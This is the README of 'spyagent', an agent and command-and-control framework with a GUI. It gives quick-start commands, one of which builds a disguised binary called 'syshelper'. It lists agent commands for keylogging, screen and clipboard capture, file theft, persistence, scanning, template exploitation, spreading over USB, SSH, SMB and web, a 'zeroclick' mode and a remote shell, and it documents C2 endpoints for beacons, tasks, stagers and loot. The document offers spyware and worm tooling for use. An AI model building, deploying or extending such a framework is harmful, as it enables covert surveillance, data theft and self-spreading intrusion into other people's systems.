# spyagent

Agent + C2 framework with Tkinter GUI.

## Quick Start

    pip install -r requirements.txt
    python gen_cve_db.py
    python c2_server.py --port 8000
    python gui.py --c2 http://127.0.0.1:8000
    python builder.py --c2 http://<C2-IP>:8000 --output syshelper
    SPY_C2=http://<C2-IP>:8000 python agent.py

## Verify

    python verify.py

## Commands

    sysinfo | screen | keylog start|stop|dump | clip
    ls <path> | cat <path> | download <path> | persist
    scan <cidr|ip> | exploit <ip:port> <template>
    spread <usb|ssh|smb|web> [args]
    zeroclick start|stop|stats
    shell <cmd> | sleep <sec> | kill

## API

    POST /beacon   {id, host, user, os, ip, arch, interval}     (public)
    POST /task     {id, cmd}                                     (public)
    POST /result   {id, tid, cmd, out}                           (public)
    POST /upload   {id, name, data(b64)}                         (public)
    GET  /stager                                                 (public)
    POST /api/stager                                             (auth)
    GET  /                                                       (?key=)
    POST /ui/task                                                (form key)
    GET  /api/agents                                             (X-API-Key)
    GET  /api/results?aid=<id>                                   (X-API-Key)
    GET  /api/loot?aid=<id>                                      (X-API-Key)
    POST /api/task {id, cmd}                                     (X-API-Key)
